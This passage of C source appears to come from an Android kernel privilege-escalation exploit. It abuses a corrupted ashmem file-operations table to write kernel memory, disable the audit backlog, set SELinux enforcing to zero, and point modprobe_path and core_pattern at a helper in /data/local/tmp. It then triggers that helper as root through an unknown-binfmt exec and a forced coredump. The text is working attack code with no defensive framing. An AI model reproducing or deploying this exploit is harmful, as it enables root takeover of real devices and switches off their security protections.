 * (a) exec a file with unknown binfmt magic -> request_module("binfmt-...")
 *     through modprobe_path (blocked if modules_disabled=1);
 * (b) crash a child with RLIMIT_CORE set -> the kernel coredump
 *     pipe-helper runs core_pattern's "|helper" as root via
 *     call_usermodehelper directly -- independent of module loading. */
static void trigger_modprobe_helper(void) {
  const char *trig = "/data/local/tmp/gmptrig";
  int tfd = open(trig, O_WRONLY | O_CREAT | O_TRUNC, 0755);
  if (tfd >= 0) {
    char magic[8] = {(char)0xde, (char)0xad, (char)0xbe, (char)0xef,
                     'B', 'I', 'N', 'F'};
    ssize_t wr = write(tfd, magic, sizeof(magic));
    if (wr < 0) {
      pr_info("modprobe trigger write failed errno=%d\n", errno);
    }
    close(tfd);
    chmod(trig, 0755);
  } else {
    pr_info("modprobe trigger open failed errno=%d\n", errno);
  }
  pid_t p = fork();
  if (p == 0) {
    char *argv[] = {(char *)trig, NULL};
    char *envp[] = {NULL};
    execve(argv[0], argv, envp);
    _exit(0);
  }
  int st = 0;
  waitpid(p, &st, 0);
  pr_info("modprobe trigger child status=0x%x\n", st);

  /* (b) coredump pipe trigger */
  pid_t c = fork();
  if (c == 0) {
    struct rlimit rl = {1024 * 1024, 1024 * 1024};
    setrlimit(RLIMIT_CORE, &rl);
    *(volatile int *)0 = 0; /* SIGSEGV -> coredump -> core_pattern helper */
    _exit(0);
  }
  int cst = 0;
  waitpid(c, &cst, 0);
  pr_info("core trigger child status=0x%x\n", cst);
}

int try_cfi_stage(void) {
  cfi_attempts++;
  int fd = open_ashmem_device();
  if (fd < 0) {
    cfi_last_step = 11;
    cfi_last_errno = errno;
    pr_error("cfi open ashmem failed errno=%d\n", errno);
    return 0;
  }
  pr_info("cfi open fd=%d fake_fops=%016zx\n", fd, (size_t)fake_fops);
  if (env_flag("GHOSTLOCK_CFI_SKIP", 0)) {
    close(fd);
    cfi_last_step = 35;
    return 0;
  }

  uintptr_t payload_base = fake_fops - FOPS_TABLE_OFF;
  uintptr_t sub_base = payload_base + RAW_SUB_BASE;

  /* slot 0: repair fake_fops->llseek (race overwrote it with &ashmem_misc.fops) */
  uint64_t llseek_val = text_addr(NOOP_LLSEEK);
  uintptr_t llseek_target = fake_fops + FOPS_LLSEEK_OFF;
  errno = 0;
  ssize_t w = -1;
  {
    unsigned char blob[24];
    memset(blob, 0, sizeof(blob));
    put64(blob, 0x10 - ASHMEM_NAME_PREFIX_LEN, sub_base);
    if (try_set_ashmem_name_blob(fd, blob, sizeof(blob)) != 0) {
      cfi_last_step = 2;
      cfi_last_errno = errno;
      pr_error("cfi set_name slot0 failed errno=%d\n", errno);
      close(fd);
      return 0;
    }
    errno = 0;
    w = read(fd, &llseek_val, sizeof(llseek_val));
  }
  pr_info("cfi llseek repair ret=%zd errno=%d target=%016zx val=%016llx\n",
          w, errno, (size_t)llseek_target,
          (unsigned long long)llseek_val);
  if (w != (ssize_t)sizeof(llseek_val)) {
    cfi_last_step = 3;
    cfi_last_errno = errno;
    close(fd);
    return 0;
  }
  cfi_dirty_seen = 1;

  /* slots 5-7: disarm audit backlog stall (permissive + kernel_t would
   * otherwise fill audit backlog and sleep up to 60s inside syscalls). */
  {
    uint32_t vals[3] = {0x1000000u, 0u, 0u};
    int slots[3] = {5, 6, 7};
    for (int i = 0; i < 3; i++) {
      unsigned char blob[24];
      memset(blob, 0, sizeof(blob));
      put64(blob, 0x10 - ASHMEM_NAME_PREFIX_LEN,
            sub_base + (uintptr_t)slots[i] * RAW_SLOT_STRIDE);
      if (try_set_ashmem_name_blob(fd, blob, sizeof(blob)) != 0) {
        cfi_last_step = 20 + i;
        cfi_last_errno = errno;
        close(fd);
        return 0;
      }
      errno = 0;
      w = read(fd, &vals[i], sizeof(vals[i]));
      pr_info("cfi audit[%d] write ret=%zd errno=%d val=%u\n", i, w, errno,
              vals[i]);
      if (w != (ssize_t)sizeof(vals[i])) {
        cfi_last_step = 23 + i;
        cfi_last_errno = errno;
        close(fd);
        return 0;
      }
    }
  }

  /* slot 1: SELinux enforcing = 0 (4-byte write, leaves ss_initialized) */
  {
    int slot = 1;
    uint32_t zero = 0;
    unsigned char blob[24];
    memset(blob, 0, sizeof(blob));
    put64(blob, 0x10 - ASHMEM_NAME_PREFIX_LEN,
          sub_base + (uintptr_t)slot * RAW_SLOT_STRIDE);
    if (try_set_ashmem_name_blob(fd, blob, sizeof(blob)) != 0) {
      cfi_last_step = 4;
      cfi_last_errno = errno;
      close(fd);
      return 0;
    }
    errno = 0;
    w = read(fd, &zero, sizeof(zero));
    pr_info("cfi selinux_enforcing=0 ret=%zd errno=%d\n", w, errno);
    if (w != (ssize_t)sizeof(zero)) {
      cfi_last_step = 5;
      cfi_last_errno = errno;
      close(fd);
      return 0;
    }
  }

  /* slot 2: modprobe_path := /data/local/tmp/gmph2 */
  const char helper[] = "/data/local/tmp/gmph2";
  {
    int slot = 2;
    unsigned char blob[24];
    memset(blob, 0, sizeof(blob));
    put64(blob, 0x10 - ASHMEM_NAME_PREFIX_LEN,
          sub_base + (uintptr_t)slot * RAW_SLOT_STRIDE);
    if (try_set_ashmem_name_blob(fd, blob, sizeof(blob)) != 0) {
      cfi_last_step = 6;
      cfi_last_errno = errno;
      close(fd);
      return 0;
    }
    errno = 0;
    w = read(fd, helper, sizeof(helper));
    pr_info("cfi modprobe_path write ret=%zd errno=%d len=%zu\n", w, errno,
            sizeof(helper));
    if (w != (ssize_t)sizeof(helper)) {
      cfi_last_step = 7;
      cfi_last_errno = errno;
      close(fd);
      return 0;
    }
  }

  /* slot 3: core_pattern := |/data/local/tmp/gmph2 */
  const char corepat[] = "|/data/local/tmp/gmph2";
  {
    int slot = 3;
    unsigned char blob[24];
    memset(blob, 0, sizeof(blob));
    put64(blob, 0x10 - ASHMEM_NAME_PREFIX_LEN,
          sub_base + (uintptr_t)slot * RAW_SLOT_STRIDE);
    if (try_set_ashmem_name_blob(fd, blob, sizeof(blob)) != 0) {
      cfi_last_step = 8;
      cfi_last_errno = errno;
      close(fd);
      return 0;
    }
    errno = 0;
    w = read(fd, corepat, sizeof(corepat));
    pr_info("cfi core_pattern write ret=%zd errno=%d len=%zu\n", w, errno,
            sizeof(corepat));
    if (w != (ssize_t)sizeof(corepat)) {
      cfi_last_step = 9;
      cfi_last_errno = errno;
      close(fd);
      return 0;
    }
  }

  /* slot 4: restore ashmem_misc.fops = &ashmem_fops */
  {
    int slot = 4;
    uint64_t orig_fops = text_addr(ASHMEM_FOPS);
    unsigned char blob[24];
    memset(blob, 0, sizeof(blob));
    put64(blob, 0x10 - ASHMEM_NAME_PREFIX_LEN,
          sub_base + (uintptr_t)slot * RAW_SLOT_STRIDE);
    if (try_set_ashmem_name_blob(fd, blob, sizeof(blob)) != 0) {
      cfi_last_step = 10;
      cfi_last_errno = errno;
      pr_warning("cfi set_name restore slot failed errno=%d\n", errno);
    } else {
      errno = 0;
      w = read(fd, &orig_fops, sizeof(orig_fops));
      pr_info("cfi ashmem_misc.fops restore ret=%zd errno=%d\n", w, errno);
    }
  }
  close(fd);

  trigger_modprobe_helper();
  cfi_last_step = 0;
  cfi_last_errno = 0;
  cfi_dirty_seen = 1;
  atomic_store(&cfi_stage_done, 1);
  root_child_done = 1;
  pr_success("cfi rawmidi chain done: helper triggered\n");
  return 1;
}
